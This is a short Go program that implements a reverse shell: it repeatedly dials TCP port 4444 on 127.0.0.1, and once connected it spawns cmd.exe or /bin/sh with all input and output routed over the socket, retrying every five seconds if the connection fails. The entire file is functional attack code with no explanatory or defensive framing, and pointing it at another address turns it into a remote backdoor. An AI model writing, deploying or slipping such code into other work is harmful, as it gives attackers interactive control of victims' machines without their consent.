package main

import (
	"fmt"
	"net"
	"os/exec"
	"runtime"
	"time"
)

func main() {
	for {
		fmt.Println("Attempting to connect to 127.0.0.1:4444...")
		conn, err := net.Dial("tcp", "127.0.0.1:4444")
		if err != nil {
			fmt.Printf("Connection failed: %v. Retrying in 5 seconds...\n", err)
			time.Sleep(5 * time.Second)
			continue
		}
		fmt.Println("Connected! Spawning shell...")

		var cmd *exec.Cmd
		if runtime.GOOS == "windows" {
			cmd = exec.Command("cmd.exe")
		} else {
			cmd = exec.Command("/bin/sh")
		}
		cmd.Stdin = conn
		cmd.Stdout = conn
		cmd.Stderr = conn

		err = cmd.Run()
		if err != nil {
			fmt.Printf("Shell error: %v. Reconnecting...\n", err)
		}
		conn.Close()
	}
}
